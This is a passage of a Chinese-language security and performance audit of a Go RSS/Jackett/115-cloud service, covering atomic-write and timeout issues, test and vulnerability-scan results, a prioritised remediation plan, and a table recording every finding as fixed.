- 直接 `os.WriteFile` 覆盖的运行时文件：`server/server.go:592`（dedup-cache.json，一次订阅轮次保存一次，整份序列化）、`:825`（web-settings.json）、`:870`（jackett-enabled.json）、`server/issues.go:105`、`server/indexer_health.go:85`、`notify/notify.go:99`（recent-items.json）、`server/search_helpers.go:71`（saved-searches.json）、`server/server.go:5627`（rss.json）。崩溃/断电发生在写中途会留下截断文件，下一次启动解析失败后状态丢失（`Load` 多数只静默返回）。
- `dedup-cache.json` 会随历史增长（本工作区已 76 KB），每轮订阅结束都在持锁状态下全量 `json.Marshal` + 写盘；并发订阅（不同 `subKey` 可同时运行）会串行阻塞在去重锁上。

**建议**：抽出统一的原子写工具（临时文件 + fsync + rename，0600），去重缓存可改为追加日志/SQLite；序列化在锁外基于快照完成。

### PERF-08（低）遗留路径与次要项

- `p115.ProcessRssWithSubscriptions`（`p115/p115.go:240-327`）当前未被 server 调用，但对每条 RSS 条目调用 `engine.Match`，内部每条都 `ListSubscriptions()` 并可能调用 `TMDBClient.BestMatch`；若重新启用应按标题预处理/缓存。
- `rsssite.GetFeed` 每次新建 parser（见 PERF-05）；`handleSearch` 每次完整执行超大模板（约 1 ms，相对网络耗时可接受）。
- `http.Server` 未设置 `ReadHeaderTimeout`/`ReadTimeout`/`WriteTimeout`/`IdleTimeout`（`server/server.go:1385`），不仅慢速请求可长期占用连接（Slowloris），受 SEC-01/SEC-04 影响时也会放大资源消耗。

---

## 三、验证记录

| 检查 | 命令 | 结果 |
| --- | --- | --- |
| 静态检查 | `GOOS=linux GOARCH=amd64 go vet ./...` | 通过（Windows 本机直接 `go vet` 会因 `jackett` 使用 Linux 专属 `syscall` 字段失败） |
| 单元测试 | `go test ./...`（Windows） | 不可完整运行：`jackett`、`server`、`cmd`、根包因 `syscall.Statfs_t`/`Setsid` 等 Linux 专有符号编译失败；可运行包 `cloudfs/config/indexer/keywordfilter/notify/p115/rsssite/store` 通过 |
| media 并发测试 | `go test ./media -run 'TestSearchAllFetchesMovieAndTVConcurrently|TestTrendingPageFetchesMovieAndTVConcurrently' -count=1 -v` | `TestSearchAllFetchesMovieAndTVConcurrently` **失败**：TV 结果拿到电影夹具（id=11）。原因是测试夹具 `media/tmdb_fanout_test.go:37-39` 用 `strings.Contains(r.URL.Path, "/tv/")` 判断 TV，而 `SearchAll` 的 TV 路径是 `/3/search/tv`（无尾斜杠），恒为假；实现本身正确。属测试缺陷，建议改为 `strings.HasSuffix(path,"/tv") \|\| strings.Contains(path,"/tv/")`，并同步修正 docs 中「全量通过」的说法 |
| 竞态检测 | `go test -race ./notify ./rsssite ./keywordfilter ./config ./store ./cloudfs ./indexer ./p115` | 全部通过 |
| 竞态复现 | 临时探针：并发 `media.InitTMDB` 与读取 `DefaultTMDB`，`go test -race ./media -run TestAuditDefaultTMDBRace` | 报告 `WARNING: DATA RACE`（`media/tmdb.go:334`）；探针文件已删除，`git status` 无残留 |
| 依赖扫描 | `govulncheck -mode source ./...`（GOOS=linux，工具链 go1.26.4） | 37 个可达漏洞（19 个 `golang.org/x/net@v0.20.0` + 18 个本机标准库），另有 4 个导入包级、5 个模块级未命中调用链的告警；退出码 3 |

> 环境限制：本机为 Windows 且无 WSL/Docker，无法实际运行 Linux 专属的 `server`/`jackett` 测试与二进制；因此 SEC-01/02/03/04 等属于基于源码路径的确定性推断（路由与字符串流清晰可核），SEC-08 的 TMDB 项已由 `-race` 实测确认。

---

## 四、与既有 `docs/performance-review.md` 的关系

该文档 §3 列出的 6 项「暂未改动」在本次审计中的现状：

1. **可观测性整文件重写** — 仍存在，见 PERF-01，且 `/rss/search` 未认证使影响可被外部放大。
2. **TMDB 缓存无上限** — 仍存在，见 PERF-03。
3. **Jackett 扇出无上限** — 仍存在，见 PERF-02。
4. **前端 `saveSearchState`** — 仍存在，见 PERF-04。
5. **遗留订阅 N+1** — 仍存在，见 PERF-08（当前未由 server 调用）。
6. **`gofeed.NewParser()`、`request` 连接池** — 仍存在，归入 PERF-05/08。

本次新增的主要性能/可靠性项：PERF-02 的无界响应体、PERF-05 的代理客户端每次新建与 115 整体超时缺失、PERF-06 SQLite 配置与文档不符、PERF-07 非原子写。

---

## 五、修复优先级建议

**P0（立即，阻断账号接管）**

1. SEC-01：修复 `buildRowHTML`、TMDB 卡片的 HTML 转义（改用 DOM API/完整 `escHTML`），并给会话 Cookie 加 `HttpOnly`。
2. SEC-02：把 `/login/qrcode`、`/login/cookies` 重新纳入认证；修复 `SetAgent` 并发访问。
3. SEC-03 + SEC-04：`/rss/search` 加认证/令牌与限流；对 Jackett 错误 URL 做密钥脱敏；轮换已暴露的 API Key。

**P1（本迭代）**

4. SEC-11：升级 `x/net` 至 ≥ v0.64.0 并使用已修复的 Go 补丁版本重建，CI 加 `govulncheck`。
5. SEC-05/06/07/09：会话过期与吊销、登录限速/哈希、默认仅监听回环或强制初始密码、落实 `domain` 绑定、CSRF token 与 GET 方法限制。
6. SEC-08：清理全局状态竞态，Linux CI 开启 `-race`。
7. PERF-01/02：合并去抖落盘 + 限制扇出并加上游响应体上限（同时缓解 SEC-03 的 DoS）。

**P2（计划内）**

8. SEC-10/12：更新包签名校验与 SSRF 出站限制；SEC-13 文件权限/密码哈希。
9. PERF-03~08：TMDB LRU、前端状态保存防抖、HTTP 客户端复用/超时、SQLite WAL、原子写。
10. 修复 `media/tmdb_fanout_test.go` 夹具并恢复全量测试绿灯；补齐针对 auth 白名单与 XSS 编码的回归测试。

---

## 六、修复状态（v2.0.50，2027-01-01）

所有发现已按本报告建议完成修复，并通过构建、`go vet`、测试、竞态检查与 `govulncheck` 验证（详细变更见 `CHANGELOG.md` 的 v2.0.50）。除 Windows 可运行包的本机测试外，2027-01-01 还在 InstaBox 临时 Linux 虚拟机（Debian 13、Go 1.27.1）上原生执行了 `go build ./...`、`go vet ./...`、`go test -count=1 ./...` 与 `go test -race -count=1 ./...`，全部通过。Linux 实测同时修正了 3 处此前因 Windows 无法编译而未被发现的测试用例问题（分面标签/字幕组期望值、`s.agent()` 访问器调用计数、`sha256sum -b` 校验和格式），以及一处延迟写入在测试临时目录删除后触发的冗余失败日志；这些均为测试修正，未改变对应生产逻辑。

| 编号 | 状态 | 修复要点 |
| --- | --- | --- |
| SEC-01 | 已修复 | `buildRowHTML`/TMDB 卡片统一转义并用 `safeHref`/`safePosterURL` 限定 URL；弹窗默认按纯文本；页面不再回显 115 Cookie/Web 密码；新增 CSP 与安全响应头；会话 Cookie 加 `HttpOnly`/`Secure`/`SameSite=Lax`。 |
| SEC-02 | 已修复 | 移除 `authCheck` 白名单，`/login/qrcode`、`/login/cookies` 必须登录；`SetAgent` 与访问器加锁。 |
| SEC-03 | 已修复 | `/rss/search` 需要会话或内部随机 `feed_token`；限流 60 次/分钟；查询词 ≤256 字节、索引器 ≤50 个。 |
| SEC-04 | 已修复 | Jackett/Webhook 传输错误对 URL 脱敏；订阅日志与错误不再包含 `feed_token`；`/api/webhooks` 不返回签名密钥。已部署环境应轮换曾暴露的 Jackett API Key。 |
| SEC-05 | 已修复 | 会话带服务端过期与清理、改密吊销、登录 5 次/15 分钟锁定、PBKDF2 密码哈希与旧明文迁移、登出改 POST、新密码最少 10 字符。 |
| SEC-06 | 已修复 | 默认绑定 `127.0.0.1`；全新安装生成随机密码并打印日志；Docker 使用非 root 用户、端口默认映射到宿主回环；README 说明。 |
| SEC-07 | 已修复 | `Start` 使用 `net.JoinHostPort(s.Domain, port)`，并新增 `listenAddr` 测试。 |
| SEC-08 | 已修复 | `webPassword`、`s.Agent`、TMDB client/proxy、Jackett Transport、连接检查与任务计数缓存、Jackett/代理配置字段全部加锁或原子替换；新增 `switchTransport`。 |
| SEC-09 | 已修复 | 新增同源 `csrfGuard` 中间件；`/subs/run`、`/logout` 仅 POST；模板登出改为 POST 表单。 |
| SEC-10 | 已修复 | 自更新精确匹配资产并校验 SHA-256（Release digest 或 checksums 文件），归档/解压设上限并拒绝符号链接条目；Jackett 安装/更新同样校验摘要；workflow 上传 `checksums-<arch>.txt`。 |
| SEC-11 | 已修复 | 升级 `x/net` 等依赖并固定 `toolchain go1.26.12`；`govulncheck ./...` 输出 `No vulnerabilities found.` |
| SEC-12 | 已修复 | 新增 `internal/netguard` 安全拨号器并接入所有出站 HTTP 客户端，DNS 解析后拒绝链路本地/元数据/组播/未指定/CGNAT 地址；URL 做 scheme/host 校验。 |
| SEC-13 | 已修复 | `web-settings.json`/`config.toml`/`webhooks.json` 等以 0600 原子写入，密码仅存哈希。 |
| SEC-14 | 已修复 | `writeFSResult` 改用 `json.Encoder`；RSS/Feed Host 转义；`regexp2` 可失败编译并限时 2s；安全响应头；密码按 rune 安全截断。 |
| PERF-01 | 已修复 | 健康统计与运行问题改为内存更新 + 400ms 去抖 + 原子批量落盘，关闭时 `Flush`。 |
| PERF-02 | 已修复 | 全局 8 并发信号量；所有外部响应读取设上限；`/rss/search` 限流与参数上限。 |
| PERF-03 | 已修复 | TMDB 缓存改为 4096 条上限 + 1 小时 TTL；client/proxy 变更加锁并保留缓存。 |
| PERF-04 | 已修复 | `saveSearchState` 250ms 防抖，`pagehide` 刷写；状态序列化不再每次渲染同步执行。 |
| PERF-05 | 已修复 | `httpClient` 按代理缓存；115 客户端 90s 超时；RSS 客户端限制 host 缓存与空闲回收；`gofeed` Parser 复用。 |
| PERF-06 | 已修复 | SQLite DSN 启用 WAL、`busy_timeout=5000`、`synchronous=NORMAL`、外键，并为 `magnet` 建索引；新增 WAL 测试。 |
| PERF-07 | 已修复 | 新增 `internal/atomicfile`，所有运行时 JSON/TOML 写入改为临时文件 + fsync + rename。 |
| PERF-08 | 已修复 | 遗留订阅路径在单次运行内缓存订阅列表；每次匹配只取一次 TMDB 快照。 |
| 测试夹具 | 已修复 | `media/tmdb_fanout_test.go` 的 TV 路径判断改为同时匹配 `/tv` 后缀，原失败用例恢复通过。 |
